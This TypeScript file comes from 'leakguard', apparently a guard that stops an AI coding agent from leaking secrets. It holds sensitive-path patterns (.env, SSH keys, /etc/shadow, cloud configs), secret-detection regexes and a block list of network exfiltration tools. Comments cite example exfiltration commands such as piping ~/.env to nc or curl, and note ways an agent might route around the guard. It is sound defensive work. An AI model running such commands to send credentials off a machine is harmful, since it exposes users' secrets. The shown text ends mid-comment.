/**
 * security.ts - Pure, testable security helpers for leakguard.
 *
 * Inspired by [@raquezha/noleaks](https://pi.dev/packages/@raquezha/noleaks).
 * These functions have no pi/ExtensionAPI dependency so they can be unit-tested
 * in isolation. Imported by index.ts.
 */

import { homedir } from "node:os";
import { existsSync, realpathSync } from "node:fs";
import { isAbsolute, join, resolve } from "node:path";
import {
  applyRedaction,
  detectAll,
  engineStatus,
  RESIDUAL_PATTERNS,
  type EngineFinding,
} from "./engine.js";
import {
  commandWords,
  shellSourceSegments,
  heredocsFedToShell,
  SHELLS,
  walkShellSource,
  stripHeredocBodies,
  unwrapWord,
} from "./core/shell-lex.js";
// One implementation of "is this an egress invocation" for both hosts. It lives
// in core/egress.ts and is lexer-based; importing it here rather than keeping a
// second binding is the whole point of 0.13.4 — two copies of one rule is how
// the hosts drifted apart in the first place.
//
// 0.13.8: the argv-scoped credential rules (inline basic-auth, credentialed URL)
// are imported for the same reason. The whole-command text versions that used to
// live in this file are what blocked `date -u` inside a heredoc.
import {
  credentialInInvocations,
  CREDENTIALED_URL_RE,
  hasEgressInvocation,
  URL_LITERAL_RE,
} from "./core/egress.js";

export interface PathPattern {
  name: string;
  pattern: RegExp;
  category: string;
}

// Path patterns that are always sensitive
export const SENSITIVE_PATH_PATTERNS: PathPattern[] = [
  // Environment files
  { name: ".env", category: "Environment", pattern: /(?:^|[\\/])\.env(?:\.[^\\/]+)?$/ },
  { name: "*.env", category: "Environment", pattern: /(?:^|[\\/])[^\\/]+\.env$/ },

  // Private keys
  { name: "id_rsa", category: "Private Keys", pattern: /(?:^|[\\/])id_rsa$/ },
  { name: "id_dsa", category: "Private Keys", pattern: /(?:^|[\\/])id_dsa$/ },
  { name: "id_ecdsa", category: "Private Keys", pattern: /(?:^|[\\/])id_ecdsa$/ },
  { name: "id_ed25519", category: "Private Keys", pattern: /(?:^|[\\/])id_ed25519$/ },
  { name: "*.pem", category: "Private Keys", pattern: /\.(?:pem)$/i },
  { name: "*.key", category: "Private Keys", pattern: /\.(?:key)$/i },
  { name: "*.p12", category: "Private Keys", pattern: /\.(?:p12|pfx)$/i },
  { name: "*.keystore", category: "Private Keys", pattern: /\.(?:keystore|jks)$/i },

  // Credential stores
  { name: "auth.json", category: "Credentials", pattern: /(?:^|[\\/])auth\.json$/ },
  { name: ".npmrc", category: "Credentials", pattern: /(?:^|[\\/])\.npmrc$/ },
  { name: ".netrc", category: "Credentials", pattern: /(?:^|[\\/])\.netrc$/ },
  { name: ".pypirc", category: "Credentials", pattern: /(?:^|[\\/])\.pypirc$/ },
  { name: ".git-credentials", category: "Credentials", pattern: /(?:^|[\\/])\.git-credentials$/ },
  { name: "credentials.*", category: "Credentials", pattern: /(?:^|[\\/])credentials\.(?:json|ya?ml|toml|ini)$/i },
  { name: "secrets.*", category: "Credentials", pattern: /(?:^|[\\/])secrets\.(?:json|ya?ml|toml|ini)$/i },

  // Cloud/platform config (home-relative)
  { name: "~/.aws/", category: "Cloud Config", pattern: /(?:^|[\\/])\.aws[\\/]/ },
  { name: "~/.azure/", category: "Cloud Config", pattern: /(?:^|[\\/])\.azure[\\/]/ },
  { name: "~/.config/gcloud/", category: "Cloud Config", pattern: /(?:^|[\\/])\.config[\\/]gcloud[\\/]/ },
  { name: "~/.docker/", category: "Cloud Config", pattern: /(?:^|[\\/])\.docker[\\/]/ },
  { name: "~/.kube/", category: "Cloud Config", pattern: /(?:^|[\\/])\.kube[\\/]/ },

  // SSH/GPG
  { name: "~/.ssh/", category: "SSH/GPG", pattern: /(?:^|[\\/])\.ssh[\\/]/ },
  { name: "~/.gnupg/", category: "SSH/GPG", pattern: /(?:^|[\\/])\.gnupg[\\/]/ },

  // Pi-specific
  { name: ".pi-secrets/", category: "Pi Secrets", pattern: /(?:^|[\\/])\.pi-secrets[\\/]/ },

  // Shell startup files
  { name: ".bashrc", category: "Shell Config", pattern: /(?:^|[\\/])\.bashrc$/ },
  { name: ".zshrc", category: "Shell Config", pattern: /(?:^|[\\/])\.zshrc$/ },
  { name: ".bash_profile", category: "Shell Config", pattern: /(?:^|[\\/])\.bash_profile$/ },
  { name: ".zshenv", category: "Shell Config", pattern: /(?:^|[\\/])\.zshenv$/ },
  { name: ".profile", category: "Shell Config", pattern: /(?:^|[\\/])\.profile$/ },

  // System credential files
  { name: "/etc/shadow", category: "System", pattern: /^\/etc[\\/]shadow$/ },
  { name: "/etc/sudoers", category: "System", pattern: /^\/etc[\\/]sudoers(?:[\\/]|$)/ },
  { name: "/etc/passwd", category: "System", pattern: /^\/etc[\\/]passwd$/ },

  // macOS Keychain
  { name: "~/Library/Keychains/", category: "macOS Keychain", pattern: /(?:^|[\\/])Library[\\/]Keychains[\\/]/ },
];

// --- Ported secret material regexes (from @raquezha/noleaks) ---
//
// Two patterns on purpose, because the same shape has opposite cost in the two
// layers that consume it:
//
//   SECRET_VALUE_RE   — commands, egress, encoding pipelines. A 64-hex blob
//                       here is suspicious: it may be an HMAC key or a hashed
//                       credential being shipped off-box. Commands are few and
//                       high-stakes, so the bare-hex branch stays.
//
//   CONTENT_VALUE_RE  — file contents and tool output. A 64-hex blob here is
//                       overwhelmingly metadata: 86 files across 18 real repos
//                       matched (`UPSTREAM_SHA` provenance, npm `integrity`
//                       digests, `sha256:` image pins, CI fixtures asserting a
//                       digest is not a secret). Reading files is high-volume
//                       and low-stakes, so bare hex is dropped.
//
// Hex with CONTEXT stays detectable in both layers via SECRET_ASSIGNMENT_RE
// (`SOME_TOKEN=<hex>`) and the assignment patterns.
// DETECTION IS DELEGATED TO betterleaks (~/.bin/betterleaks)
//
// The 31 hand-written regexes that used to live here were removed after
// measurement: betterleaks (471 rules, maintained upstream) covered 27 of the
// 29 token shapes they caught. The 2 residual shapes live in engine.ts, each
// with the measurement that justifies it.
//
// Keeping a hand-written copy of rules the engine already owns bought no
// coverage and could only drift. What replaces the removed regexes is NOT more
// regexes -- it is thin adapters, so every caller keeps its previous contract
// while the rule set is maintained elsewhere.
//
// The bare-hex tradeoff documented below is now handled by the engine's own
// entropy and context rules, which is why the two surviving regexes are narrow.

export const SECRET_VALUE_RE = /(bearer\s+[a-z0-9._~+/=-]{12,}|op:\/\/[^\s"']+)/i;

/** Same as SECRET_VALUE_RE: both layers now defer to the engine. */
export const CONTENT_VALUE_RE = /(bearer\s+[a-z0-9._~+/=-]{12,}|op:\/\/[^\s"']+)/i;
/**
 * PEM markers are case-SENSITIVE: a real key file writes BEGIN in uppercase.
 * The lowercase substring appears inside secret DETECTORS, which must not flag.
 */
export const PEM_RE = /-----BEGIN [A-Z ]*PRIVATE KEY-----/;

export const SECRET_KEY_RE = /(^|[^a-z0-9])(authorization|cookie|password|passwd|pwd|secret|token|api[_-]?key|access[_-]?key|private[_-]?key|credential|refresh[_-]?token|id[_-]?token)([^a-z0-9]|$)/i;

/**
 * A credential key with a VALUE attached, in any of the shapes a command writes:
 *
 *   token: abc            YAML / JSON-ish / header-ish
 *   "token": "abc"        JSON object literal
 *   --token abc           CLI flag
 *   --token=abc           CLI flag, joined
 *   TOKEN=abc             assignment
 *
 * SECRET_KEY_RE matches the NAME anywhere, which is the right question for
 * "does this payload mention a credential" and the wrong one for "does this
 * command carry a credential off the machine". Measured over this project's own
 * sessions: 8 of the 8 real blocks in one session were the NAME without a value
 * -- `grep -iv -E "token|key|secret"`, `echo "field name: token"`,
 * `grep -rn "invalid token format"`, and `echo NEEDS_PASSWORD` (matched because
 * `_PASSWORD` ends the word). A bare name is documentation, a filter, or an
 * error string; it is not a leak.
 *
 * The value class excludes a `<` or `>` placeholder and requires at least three
 * characters that are not shell metacharacters, so `token: <redacted>` and
 * `token=""` stay clean while `token: 123:AAH...` does not.
 */
/**
 * The key set shared by the name-with-value rule and by the exfil name check.
 * One definition so a key added here cannot be visible to one rule and not the
 * other — that drift is how `secret` came to match a bare word.
 */
const CREDENTIAL_KEY = "(?:authorization|cookie|password|passwd|pwd|secret|token|api[_-]?key|access[_-]?key|private[_-]?key|credential|refresh[_-]?token|id[_-]?token)";

/**
 * A value that is a PLACEHOLDER, an EXPRESSION, or a bare word of prose — never
 * a credential. The rule above is a shape test; these are the shapes that look
 * like a shape but carry nothing.
 *
 * `dummy`, `present`, `enabled`, `your-key-here`, `<redacted>` and `%s` are all
 * things a human or a script writes INSTEAD of a secret. Treating them as one
 * is what made `echo "secret-tool: present"` a block: the bare-word separator
 * turned a hyphenated noun into a key/value pair.
 */
export const PLACEHOLDER_VALUE_RE = /^(?:dummy|placeholder|example|sample|changeme|change[-_]?me|present|enabled|disabled|unset|empty|true|false|none|null|redacted|string|value|todo|tbd|secret|xxx+|your[-_]|my[-_]|<|>|%|\$|\{\{)/i;

/**
 * Placeholders that a human writes to fill in LATER, as opposed to a word that
 * merely resembles a value. Suffix-based because the prefix varies
 * (`your-key-here`, `api-key-goes-here`, `token-here`).
 */
export const PLACEHOLDER_SUFFIX_RE = /[-_](?:here|goes[-_]here|placeholder|redacted)$/i;

/** True when `value` is a placeholder rather than a credential. */
export function isPlaceholderValue(value: string): boolean {
  return PLACEHOLDER_VALUE_RE.test(value) || PLACEHOLDER_SUFFIX_RE.test(value);
}

/**
 * Type annotations that a name can be bound to in a declaration or a docstring.
 *
 * `token: str` and `TOKEN: Optional[str]` are a SCHEMA, not a credential, and a
 * type name is not a literal value. Kept apart from PLACEHOLDER_VALUE_RE so the
 * two reasons stay readable: a placeholder says "fill me in", a type says "this
 * is a declaration".
 */
export const TYPE_ANNOTATION_RE = /^(?:str|int|float|bool|bytes|string|number|boolean|any|object|dict|list|array|map|unknown|never|void|optional|union|literal|\[|\{|<)[\w\[\]{}(), |.:>]*$/i;

/**
 * The literal class for a bare-space value (`--token X`).
 *
 * A space-separated operand stops at the first `:`, because `:` inside a
 * prose phrase is punctuation, not part of a token. This is what keeps
 * `token:str` and `secret-tool: present` clean without needing to enumerate
 * every noun a human might write.
 */
const BARE_VALUE = "[A-Za-z0-9._~+/=-]{3,}";

/** A value bound by `:`/`=` may contain `:` (Telegram bot tokens look like `123:AAH…`). */
const BOUND_VALUE = "[A-Za-z0-9._~+/=:-]{3,}";

export const SECRET_KEY_WITH_VALUE_RE = new RegExp(
  "(?:-{1,2})?" +
    CREDENTIAL_KEY +
    "[\\\"']?\\s*" +
    // Separators: `:`/`:=`/`=` bind a value directly; a bare space only counts
    // when the key is dash-prefixed, because `--token VALUE` is a flag while
    // `token VALUE` is two words of prose.
    //
    // The bare-space case used to also accept an arbitrary `-{1,2}\S+\s`
    // separator, which made `secret-tool: present` parse as key `secret` +
    // separator `-tool: ` + value `present`. A hyphenated NOUN is not a flag, so
    // that alternative is gone: only a dash-prefixed KEY binds by space.
    "(?:[:=]" +
    "|(?<=-{1,2}" +
    CREDENTIAL_KEY +
    "[\\\"']?)\\s+)" +
    "\\s*[\\\"']?" +
    "(?!<|>)(?![\\\"']?\\s*(?:$|[;,)}\\]]))" +
    "(" +
    BOUND_VALUE +
    "|" +
    BARE_VALUE +
    ")",
  "i"
);

/**
 * True when a name-with-value match carries a VALUE, not a placeholder.
 *
 * The regex answers "does this look like name = something". It cannot answer
 * "is that something a credential", and answering both with one expression is
 * what blocked `echo "secret-tool: present"` and `token: dummy`.
 */
export function hasNamedSecretValue(text: string): boolean {
  const re = new RegExp(SECRET_KEY_WITH_VALUE_RE.source, "gi");
  let m: RegExpExecArray | null;
  while ((m = re.exec(text)) !== null) {
    const value = (m[1] ?? "").replace(/^["']|["']$/g, "");
    if (value.length < 3) continue;
    if (isPlaceholderValue(value)) continue;
    if (TYPE_ANNOTATION_RE.test(value)) continue;
    return true;
  }
  return false;
}

/**
 * A KEY=value assignment whose value is a LITERAL, not an expression.
 *
 * `TOKEN_K = "to" + "ken"` is not a credential. The value is a concatenation,
 * which is how a model writes a placeholder that dodges a shape test — and
 * blocking it teaches obfuscation, the exact behaviour this extension exists to
 * prevent. Same for `f"{prefix}abc"`, `os.getenv(...)`, `%s` templates and
 * `your-key-here`.
 */
export const SECRET_ASSIGNMENT_RE = /(^|\n)[ \t]*[A-Z0-9_]*(TOKEN|SECRET|PASSWORD|PASSWD|API_?KEY|ACCESS_?KEY|PRIVATE_?KEY|CREDENTIAL|AUTH_?KEY|AUTH_?TOKEN|CONNECTION_?STRING|DSN)[A-Z0-9_]*[ \t]*=[ \t]*([^\n]+)/i;

/**
 * Judge the text to the right of a credential `=` on one line.
 *
 * Exported because three layers ask the same question — the command layer, the
 * content layer, and the shape reporter — and they must agree; when they did
 * not, the model was told "secret assignment" about a concatenation.
 */
export function assignmentValueIsSecret(rhs: string): boolean {
  // A trailing comment is not part of the value.
  const code = rhs.replace(/\s+#.*$/, "").trim();
  if (code === "") return false;

  // 1. Quoted literal: the quote CLOSES on this token and the inside carries no
  //    quote of its own. `"abc123"` is a literal; `"to" + "ken"` is a
  //    concatenation, where an earlier version happily matched from the first
  //    quote to the LAST one and read the whole expression as one string.
  const quoted = /^(["'])([^"']*)\1\s*(?:$|[;#]|,|\))/.exec(code);
  if (quoted) return !isPlaceholderValue(quoted[2]!) && quoted[2]!.length >= 3;

  // 2. A concatenation, call, template, keypath or format placeholder on the
  //    right-hand side means the literal credential is not in this text.
  if (/\+|\(|\[|\$|%s|%d|\{|\}|f["']|r["']/.test(code)) return false;

  const first = (code.split(/\s+/)[0] ?? "").replace(/^["']|["']$/g, "");
  if (first.length < 3) return false;

  // 3. A placeholder is never a credential.
  if (isPlaceholderValue(first) || TYPE_ANNOTATION_RE.test(first)) return false;

  // 4. Dotted or bare identifier = a REFERENCE, not a literal (`TOKEN =
  //    self.token`, `TOKEN = config`). Identifier means LETTERS: a run with a
  //    digit in it is a literal that merely looks like a word
  //    (`abc123def456`), which is exactly the base32/hex shape a secret has.
  if (/^[A-Za-z_][A-Za-z0-9_]*\.[A-Za-z0-9_.]+$/.test(first)) return false;
  if (/^[a-z][a-z_]*$/.test(first)) return false;

  return true;
}

/** True when `text` contains at least one KEY=literal-secret assignment. */
export function isSecretAssignment(text: string): boolean {
  const re = new RegExp(SECRET_ASSIGNMENT_RE.source, "gi");
  let m: RegExpExecArray | null;
  while ((m = re.exec(text)) !== null) {
    if (assignmentValueIsSecret(m[3] ?? "")) return true;
  }
  return false;
}
export const ENV_DUMP_RE = /(^|[;&|\s])(env|printenv|set|export)(\s*(#.*)?$|\s*[;&|>])/;
export const SENSITIVE_EXPANSION_RE = /\$(\{)?[A-Z0-9_]*(TOKEN|SECRET|PASSWORD|PASSWD|API_?KEY|ACCESS_?KEY|PRIVATE_?KEY|CREDENTIAL)[A-Z0-9_]*(\})?/i;
export const SUSPICIOUS_CONTROL_RE = /[\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f-\u009f\u00ad\u200b-\u200f\u2028-\u202e\ufeff\u2060-\u2069]/;

// Tools that can read/print/transform file contents
export const TRANSFORM_COMMANDS = new Set([
  "cat", "less", "more", "head", "tail", "grep", "egrep", "fgrep", "rg", "sed", "awk",
  "perl", "python", "python3", "ruby", "node", "jq", "yq", "cp", "mv", "scp", "rsync",
  "tar", "zip", "gzip", "gunzip", "base64", "xxd", "hexdump", "strings", "openssl",
  "gpg", "vi", "vim", "nvim", "nano", "code", "open", "bat", "source", ".",
  "git show", "git cat-file", "ls-tree",
]);

// Critical system utilities blocked even as nested arguments.
//
// `chmod`/`chown` are NOT here: they are ordinary, daily commands and blocking
// every invocation is a false positive (adding the exec bit to a script was
// blocked during an ordinary task). They are handled by
// `checkPrivilegeEscalation` instead, which blocks only the shapes that can
// actually damage the machine or widen access.
export const CRITICAL_UTILITIES = new Set([
  "passwd", "useradd", "userdel", "mkfs", "dd", "shred",
]);

// Permission-changing commands. Blocked only in a dangerous shape, not on sight.
export const PERMISSION_COMMANDS = new Set(["chmod", "chown"]);

// Discovery / exfiltration tools
export const DISCOVERY_EXFIL = new Set([
  "curl", "wget", "nc", "netcat", "ncat", "socat", "ftp", "sftp", "ssh", "scp",
  "rsync", "nmap", "tcpdump", "wireshark", "telnet", "tftp",
]);

// A real network invocation: the tool name at the start of a command position
// (start of string, after a shell separator, or after sudo/env). This is
// stricter than a word-boundary match on the tool name, which fires on prose.
// A sink counts when it is in COMMAND POSITION. The separators are augmented
// with the argv of an inner shell (`sh -c`, `bash -lc`), because
// `docker exec app sh -c 'curl -d @- https://x'` places `curl` after `-c`, not
// after `;`. 0.13.2: without this, quoting the sink made it invisible and the
// whole dump-detection fix could be stepped around by nesting one shell deeper.
export const EXFIL_INVOCATION_RE = new RegExp(
  "(?:^|[;&|(]|\\$\\(|\\b[a-z]*sh\\s+-[a-z]*c)\\s*(?:sudo\\s+)?(?:" +
    [...DISCOVERY_EXFIL].sort((a, b) => b.length - a.length).join("|") +
    ")\\b",
  "i"
);

// A path that names a credential store. This is sensitive material on its own:
// `nc host < ~/.env` leaks whatever is in that file, whatever its contents are.
//
// The trailing boundary is an explicit delimiter class, NOT `\b`. `\b` only
// requires a non-word character, so `}` satisfies it and the Go template field
// `{{.Config.Env}}` matched as if it were a `.env` path — `docker inspect
// --format "{{.Config.Env}}"` was then blocked as network egress carrying a
// secret. A template field names a property on an object; it is not a file.
const SENSITIVE_SEGMENT = String.raw`\.(?:env|aws|ssh|gnupg|kube|docker|npmrc|pypirc|netrc|git-credentials|secrets)`;
const SENSITIVE_BOUNDARY = String.raw`(?=[\s/'"\x60)\]},;:|&>\\]|$)`;

// Credential material that is NAMED, not dotted, so it needs its own alternative.
//
// The segment above only sees dotted stores (.env, .aws, …) plus the `\\.env`
// case, which left the most important private key on a modern machine invisible:
// `id_ed25519` did not match while `id_rsa` did. Measured before adding, so this
// is not speculative: none of these fire anywhere in the 1,347 real commands of
// the two session corpora.
//
// A bare `.key`/`.pem` is deliberately NOT included as a catch-all. `.pem` never
// fired, but `.key` matches ordinary JavaScript — `row.key`, `event.key` — twice
// in that corpus. Making every React file look like a credential is exactly the
// trade this project keeps losing on, so the extensions are enumerated narrowly
// (`.p12`, `.pfx`, `.jks` keystores) and the default key names are matched whole.
const SENSITIVE_NAMED = String.raw`(?:` +
  [
    String.raw`id_(?:rsa|ed25519|ecdsa|dsa)`, // default SSH keys, .pub excluded by the boundary
    String.raw`credentials\.json`,
    String.raw`secrets\.(?:json|ya?ml)`,
    String.raw`\.security\.ya?ml`, // picoclaw/mercury agent config; the LEADING dot
    // keeps `.github/workflows/security.yml` readable, which is why this is a
    // dotted name and not a bare `security.yml` alternative.
    String.raw`service-account\.json`,
    String.raw`\.htpasswd`,
    String.raw`terraform\.tfstate`,
    String.raw`\.vault-token`,
    String.raw`[\w-]+\.(?:pem|p12|pfx|jks)`, // a FILE with a key extension
  ].join("|") +
  `)`;

// A Go template action (`{{ ... }}`). Inside one, a dotted identifier is a field
// path on a value, never a filename, so the `.env` alternative must not apply.
const GO_TEMPLATE_RE = /\{\{[^}]*\}\}/g;

export const SENSITIVE_PATH_RE = new RegExp(
  `(?:${SENSITIVE_SEGMENT}${SENSITIVE_BOUNDARY}|${SENSITIVE_NAMED}${SENSITIVE_BOUNDARY}|\\.env(?![\\w-]))`,
  "i"
);

/**
 * Decide whether a `chmod`/`chown` invocation is actually dangerous.
 *
 * Blocking every permission change is a false positive on ordinary work (adding
 * an exec bit to a script, fixing group ownership on a build dir), and a guard
 * that cries wolf on daily commands trains the agent to route around it.
 *
 * Dangerous means one of:
 *   - a world-writable target (`777`, `o+w`, `a+w`, `+w`) - anyone can modify it;
 *   - escalation (`sudo`/`doas`/`su`) - needs privileges we should not hand out;
 *   - a recursive change at or above the filesystem root, `$HOME`, or `/etc`.
 *
 * Returns the reason, or undefined when the command is an ordinary change.
 */
export function permissionChangeDanger(command: string, words: string[]): string | undefined {
  const lowered = words.map((w) => w.toLowerCase());
  // `-R`, `-r`, `-rf`, `-Rh`, `--recursive` all count; but only a flag token.
  const recursive = lowered.some((w) => /^-[a-z]*r[a-z]*$/i.test(w) || w === "--recursive");

  // World-writable: 777, 0777, 666-style modes, or the symbolic equivalents.
  for (const w of words) {
    const mode = w.replace(/^0+/, "");
    if (/^[0-7]{3,4}$/.test(w) || /^[0-7]{1,4}$/.test(mode)) {
      const digits = mode.padStart(3, "0").slice(-3);
      // other-write bit set
      if (Number(digits[2]) & 2) {
        return `command sets world-writable permissions (${w})`;
      }
    }
    if (/^[oa]\+w$/.test(w) || /^\+w$/.test(w)) {
      return `command sets world-writable permissions (${w})`;
    }
  }

  if (lowered.some((w) => w === "sudo" || w === "doas" || w === "su")) {
    return "command changes permissions with privilege escalation";
  }

  if (recursive) {
    for (const w of words) {
      if (/^[-+]/.test(w)) continue;
      const p = w.replace(/\/+$/, "") || "/";
      const rootish = new Set(["/", "/etc", "/usr", "/var", "/home", "/opt", "/root"]);
      if (rootish.has(p) || p === "$" + "HOME" || p === "~") {
        return `command changes permissions recursively at ${p}`;
      }
    }
  }

  // A chmod/chown naming a sensitive path is still a real concern.
  for (const w of words) {
    if (/^[-+]/.test(w)) continue;
    const sens = checkPathSensitivity(resolvePath(process.cwd(), w));
    if (sens.matched) return `command changes permissions on protected path: ${w}`;
  }

  return undefined;
}

/** Drop Go template actions so their field paths cannot read as filenames. */
export function withoutGoTemplates(command: string): string {
  return command.replace(GO_TEMPLATE_RE, " ");
}

/** True when the quoted pattern is an anchored uppercase NAME class with no value tail. */
function isNamesOnlyPattern(pattern: string): boolean {
  const p = pattern.trim();
  if (!p.startsWith("^")) return false;
  // Strip character classes first: `[A-Z_]` is exactly what we WANT, and its
  // brackets must not be mistaken for wildcard syntax. Its quantifier is part
  // of the class expression, so consume `*`/`+`/`?`/`{n,m}` immediately after.
  const outside = p.slice(1).replace(/\[(?:\\.|[^\]\\])*\][*+?]?(?:\{\d*,?\d*\})?/g, "");
  // Any wildcard left outside a class can consume the value after `=`.
  if (/[.*?]/.test(outside)) return false;
  // A `=` must be the last thing or absent: `=` followed by anything prints it.
  const eq = outside.indexOf("=");
  if (eq !== -1 && eq !== outside.length - 1) return false;
  // Must actually mention an uppercase-name class or a run of name chars.
  return /\[A-Z0-9_/.test(p) || /[A-Z][A-Z0-9_]{1,}/.test(p);
}

/**
 * True when the whole command is a names-only INSPECTION of a sensitive file.
 *
 * The distinction this encodes: `grep -o '^[A-Z_]*=' .env` proves a variable
 * EXISTS without emitting anything after the `=`. That is the remedy leakguard
 * itself recommends ("ask for the key NAMES only"), yet it was blocked by the
 * same rule as `cat .env` because both mention a sensitive path next to an ssh
 * invocation. Blocking the recommended remedy is worse than blocking nothing:
 * the model is then left with no legal move and burns turns probing variants.
 *
 * This is an ALLOW-LIST, deliberately narrow, because a false negative here
 * leaks values. All of these must hold:
 *   1. exactly one names-only grep, whose quoted pattern is an anchored
 *      uppercase NAME class with no value tail (see isNamesOnlyPattern),
 *      and whose file argument IS the sensitive path;
 *   2. with that grep removed, no sensitive path, secret key name or env dump
 *      remains anywhere in the command;
 *   3. no tool that could read or move the file remains. `ssh h 'grep ...' ;
 *      cat .env` fails (2). `ssh h 'grep ...' | curl -d @-` fails (3).
 *
 * Runs on the dequoted text so quoting/escaping variants collapse to one shape;
 * an attacker cannot escape by re-quoting when the check is on the value.
 */
export function isNamesOnlyInspection(command: string): boolean {
  const deq = command
    .normalize("NFKC")
    .replace(/\\(.)/g, "$1")
    .replace(/['"]/g, "");

  const g = /\bgrep\s+(?:-[a-zA-Z]*o[a-zA-Z]*|--only-matching)\s+(\S+)\s+(\S+)(?:\s|$)/.exec(deq);
  const c = /\bcut\s+(?:-d\s*(\S+)|--delimiter[= ](\S+))?\s*((?:-[a-zA-Z0-9]+\s+)*)(\S+)/.exec(deq);
  const a = /\bawk\s+(?:-F\s*(\S+)|--field-separator[= ](\S+))\s*'?([^']*)'?\s+(\S*)/.exec(deq);

  if (g) {
    const pattern = g[1]!;
    const file = g[2]!;
    if (!isNamesOnlyPattern(pattern)) return false;
    if (!SENSITIVE_PATH_RE.test(withoutGoTemplates(file))) return false;
  } else if (c) {
    // `cut -d= -f1 FILE`: field 1 is the NAME. Field 2+ is the value, and
    // `-c` (characters) or a range (`-f1-2`, `-f1,2`) can reach past the `=`.
    const flags = c[3] || "";
    const file = c[4]!;
    if (!/-f\s*1(\s|$)/.test(flags)) return false;
    if (/-c\b|\b--characters\b/.test(flags)) return false;
    if (/[-,]/.test(flags.replace(/-f\s*1(\s|$)/, ""))) return false;
    if (!SENSITIVE_PATH_RE.test(withoutGoTemplates(file))) return false;
  } else if (a) {
    // `awk -F= '{print $1}' FILE`: field 1 only. `$2`, `$0`, `print` with no
    // field, or any expression can emit the value side.
    const prog = a[3] || "";
    const file = a[4]!;
    if (!/^\s*\{\s*print\s+\$1\s*\}\s*$/.test(prog)) return false;
    if (!file || !SENSITIVE_PATH_RE.test(withoutGoTemplates(file))) return false;
  } else {
    return false;
  }

  const rest = deq.replace(g ? g[0] : (c ? c[0] : a![0]), " ");
  if (SENSITIVE_PATH_RE.test(withoutGoTemplates(rest))) return false;
  if (SECRET_KEY_RE.test(rest)) return false;
  if (ENV_DUMP_RE.test(rest.toLowerCase())) return false;

  // Nothing that could read, copy or transform the file may remain. Aggregators
  // (sort/uniq/wc/head/tail) only reorder or count the NAME lines already
  // produced, and ssh is the transport that was just validated.
  const forbidden = [
    "cat", "tee", "cp", "mv", "scp", "rsync", "dd", "tar", "zip", "gzip",
    "base64", "xxd", "hexdump", "openssl", "gpg", "sed", "python",
    "python3", "node", "ruby", "perl", "jq", "yq", "source", "curl", "wget",
    "nc", "netcat", "socat", "ftp", "sftp", "nmap",
  ];
  const tokens = rest.split(/[^a-zA-Z0-9_.\/@-]+/).filter(Boolean);
  for (const t of tokens) {
    const base = t.toLowerCase().split("/").pop() ?? t.toLowerCase();
    if (forbidden.includes(base)) return false;
  }
  return true;
}

export function matchesSensitivePath(command: string): boolean {
  return SENSITIVE_PATH_RE.test(withoutGoTemplates(command));
}

// Tools used to transform/encode material for smuggling
export const ENCODE_TOOLS = new Set(["base64", "xxd", "openssl", "gpg", "hexdump"]);

// ============================================================================
// Path utilities
// ============================================================================

export function normalizePath(path: string): string {
  return path.replaceAll("\\", "/");
}

export function expandHome(path: string): string {
  if (path.startsWith("~/") || path === "~") {
    return join(homedir(), path.slice(1));
  }
  return path;
}

/**
 * Resolve a path to its real on-disk location (symlink guard).
 * Falls back to logical resolution if the target does not exist yet.
 */
export function resolvePath(cwd: string, path: string): string {
  const expanded = expandHome(path);
  const logical = isAbsolute(expanded) ? expanded : resolve(cwd, expanded);
  try {
    return realpathSync(logical);
  } catch {
    return logical;
  }
}

/**
 * Templates that are committed to a repo by convention.
 *
 * `.env.example`, `.env.sample`, `.env.template` and `.env.dist` are the shapes
 * `.gitignore` files are written around: they hold placeholder names for other
 * people to copy, which is why they are tracked while `.env` is not. Reading one
 * is ordinary work ("what variables does this project need?"), and blocking it
 * gives the agent no legal move for the most common onboarding question there is.
 *
 * Narrow on purpose: this is an exact-name list, not a `.env.*` wildcard, because
 * `.env.production` and `.env.local` hold real values.
 */
const COMMITTED_ENV_TEMPLATES = /\.env\.(?:example|sample|template|dist)$/i;

export function checkPathSensitivity(path: string): { matched: boolean; pattern?: PathPattern } {
  const normalized = normalizePath(path);
  if (COMMITTED_ENV_TEMPLATES.test(normalized)) return { matched: false };

  for (const pattern of SENSITIVE_PATH_PATTERNS) {
    if (pattern.pattern.test(normalized)) {
      return { matched: true, pattern };
    }
  }

  return { matched: false };
}

// ============================================================================
// Shell utilities (ported)
// ============================================================================

export function shellWords(command: string): string[] {
  return command.match(/(?:[^\s"']+|"[^"]*"|'[^']*')+/g)?.map((word) => word.replace(/^['"]|['"]$/g, "")) ?? [];
}

/**
 * Git object hashes (and short SHAs) are 7-40 char hex runs — benign, not
 * secrets. Strip them before high-entropy hex matching so legitimate git
 * commands (git show/cat-file/checkout/reset <sha>) are not false-positive
 * blocked.
 *
 * Commit SHAs are routinely echoed inside longer hex contexts (a 40-char SHA
 * followed by more hex characters in a log line), so the strip is anchored on
 * word boundaries — exactly how git prints them.
 */
export function stripGitSHAs(text: string): string {
  return text.replace(/\b[0-9a-f]{7,40}\b/gi, " ");
}

/**
 * Human-readable name for the first secret pattern that matches `text`.
 * Used to tell the model WHAT matched instead of a bare "secret-looking
 * material", which forced blind retries (see docs/leakguard-token-burn.md).
 */
export function describeSecretMatch(text: string): string | undefined {
  // The engine already returns a human name per rule (engine.ts RULE_NAMES), so
  // this no longer guesses from regex order -- it reports what actually fired.
  const { findings } = detectAll(text);
  if (findings.length > 0) return findings[0]!.name;
  if (PEM_RE.test(text)) return "Private Key Block";
  if (isSecretAssignment(text)) return "secret assignment (KEY=value)";
  return undefined;
}

/**
 * The offending line with the secret itself masked, so the model can locate the
 * problem without ever seeing the value. This is the difference between "your
 * write was blocked" and "line 12 defines a GitHub PAT" — the former costs a
 * blind retry, the latter costs nothing.
 */
export function locateSecretMatch(text: string): string | undefined {
  // The engine reports StartLine/StartColumn, so masking is exact: replace the
  // reported value on the reported line, leaving every other line untouched.
  const { findings } = detectAll(text);
  if (findings.length > 0) {
    const first = findings[0]!;
    const lines = text.split("\n");
    const line = lines[Math.max(0, (first.line ?? 1) - 1)] ?? "";
    const masked = line.split(first.value).join(`[${first.name}]`);
    return `line ${first.line ?? 1}: ${masked.trim().slice(0, 120)}`;
  }
  const lines = text.split("\n");
  for (let i = 0; i < lines.length; i++) {
    const line = lines[i]!;
    if (line.trim().length === 0) continue;
    if (!PEM_RE.test(line) && !isSecretAssignment(line)) continue;
    return `line ${i + 1}: ${line.trim().slice(0, 120)}`;
  }
  return undefined;
}

/**
 * Paths where example credentials are LEGITIMATE and must not be treated as
 * leaks: documentation, sample configs, test fixtures, vendored upstream code.
 *
 * Measured: of the 50 content-layer hits across 18 real repos, nearly all sat in
